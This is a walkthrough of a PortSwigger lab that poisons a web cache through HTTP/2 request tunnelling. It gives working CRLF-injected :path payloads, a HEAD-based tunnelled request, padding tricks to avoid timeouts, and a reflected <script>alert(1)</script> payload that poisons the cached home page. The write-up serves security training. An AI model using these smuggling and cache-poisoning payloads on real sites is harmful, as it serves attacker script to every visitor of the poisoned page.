# [Web cache poisoning via HTTP/2 request tunnelling](https://portswigger.net/web-security/request-smuggling/advanced/request-tunnelling/lab-request-smuggling-h2-web-cache-poisoning-via-request-tunnelling)

**Goal:** Poison the cache so that when the victim loads the home page,
their browser runs `alert(1)`.
A victim visits the home page every 15 seconds.

---

## 1. The idea in plain words

- The site speaks **HTTP/2** at the front.
- The front-end **rewrites** your request into **HTTP/1.1** for the back-end.
- It does **not** clean the `:path` properly.
- So you can hide **newlines** inside `:path`.
- Those newlines let you **smuggle a second request** inside the first.
- That hidden request is the **tunnelled** request.
- You use it to put an **XSS payload** into the cached home page.

---

## 2. Set up Repeater

1. Send `GET /` to **Repeater**.
2. Open the **Inspector** panel (right side).
3. Open **Request Attributes**.
4. Check that **Protocol = HTTP/2**.

You will edit the `:path` value using the Inspector.

> In the Inspector value box, each line break becomes a real `\r\n`. (shift+enter)
> Use the Request Header editor to change the `:path` value.
> Burp will say the request is **"kettled"**.

---

## 3. Step one: prove the injection works

Set `:path` to:

```
/?cachebuster=1 HTTP/1.1
Foo: bar
```

- Send it.
- You still get a **normal response**.
- This proves you can inject through `:path`.

---

## 4. Step two: tunnel a second request

Change the method to **HEAD**.

Set `:path` to:

```
/?cachebuster=2 HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net

GET /post?postId=7 HTTP/1.1
Foo: bar
```

Why each line matters:

- The **Host** line keeps the main request valid.
- The **blank line** ends the first request.
- `Foo: bar` at the end **soaks up** the `HTTP/1.1` the front-end adds.
- Leave **no newline** after `Foo: bar`.

---

## 5. Why it can TIME OUT (read this if it hangs)

A timeout here is a **size problem**, not a syntax problem.

```mermaid
flowchart TD
    BE["Back-end sends TWO responses"]
    H["1 - HEAD response<br/>Headers only, no body<br/>Says Content-Length = 8000"]
    T["2 - Tunnelled response<br/>The bytes you want<br/>Only 3000 bytes long"]
    F["Front-end reads the body<br/>Trusts Content-Length<br/>Reads 3000 bytes, then waits for 5000 more"]
    X["Nothing left to read<br/>Connection hangs = TIMEOUT"]
    FIX["THE FIX<br/>Make the tunnelled response bigger than Content-Length<br/>1. Send plain GET / and note its Content-Length as N<br/>2. Use a longer page or add padding so the response is longer than N"]

    BE --> H
    BE --> T
    H --> F
    T --> F
    F --> X
    X --> FIX

    classDef blue fill:#E6F1FB,stroke:#378ADD,color:#0C447C;
    classDef amber fill:#FAEEDA,stroke:#EF9F27,color:#633806;
    classDef gray fill:#F1EFE8,stroke:#888780,color:#2C2C2A;
    classDef red fill:#FCEBEB,stroke:#E24B4A,color:#A32D2D;
    classDef teal fill:#E1F5EE,stroke:#1D9E75,color:#04342C;

    class H blue
    class T amber
    class F gray
    class X red
    class FIX teal
```

**The rule:**

> The tunnelled response must be **bigger** than the home page's `Content-Length`.

What to do:

- Send a plain `GET /` and note its **Content-Length** (call it **N**).
- Make your tunnelled response **longer than N**.
- Try a different `postId`. `postId=7` worked here.

---

## 6. Step three: find the XSS gadget

- Send `GET /resources`.
- It **redirects** to `/resources/`.
- The query string is **reflected without escaping**.
- That is the gadget we need for XSS.

---

## 7. Step four: tunnel the XSS payload (with padding)

Set `:path` to:

```
/?cachebuster=3 HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net

GET /resources?<script>alert(1)</script>PADDING HTTP/1.1
Foo: bar
```

- Replace `PADDING` with lots of filler, e.g. `abcdefghij` repeated
  many times (hundreds of characters).
- You need enough so the tunnelled response is **longer than N**.
- Still timing out? -> **add more padding**. (8000-10000)
- When it works, your `<script>` payload is reflected in the response.

---

## 8. Step five: poison the cache

Now remove the cachebuster so the path is just `/`:

```
/ HTTP/1.1
Host: YOUR-LAB-ID.web-security-academy.net

GET /resources?<script>alert(1)</script>PADDING HTTP/1.1
Foo: bar
```

Then:

1. Send it a few times until the cache is **poisoned**.
2. Keep resending every **~5 seconds** to keep it poisoned.
3. The victim visits the home page every 15 seconds.
4. `alert(1)` fires -> **lab solved**.

---

## 9. The payload that solved it

Final `:path` value (padding shortened here: use a long filler string):

```
/ HTTP/1.1
Host: 0af9003603f70cf881c8cab0005e009e.web-security-academy.net

GET /resources?<script>alert(1)</script>abcdefghijabcdefghij...[repeat to ~9000+ chars]... HTTP/1.1
Foo: bar
```

Notes:

- Swap in **your own** lab ID.
- The padding length is what matters: it must push the response past N.

---

## 10. Quick checklist

| Check                                   | Why it matters                                        |
| --------------------------------------- | ----------------------------------------------------- |
| Protocol = HTTP/2                       | Tunnelling relies on the HTTP/2 -> HTTP/1.1 downgrade |
| Method = HEAD (tunnelling step)         | Lets you read the hidden response                     |
| Host line before the blank line         | Keeps the main request valid                          |
| `Foo: bar` at the end, no newline after | Absorbs the appended `HTTP/1.1`                       |
| Tunnelled response longer than N        | Stops the timeout                                     |
| Final path = `/` (no cachebuster)       | Poisons the real home page                            |
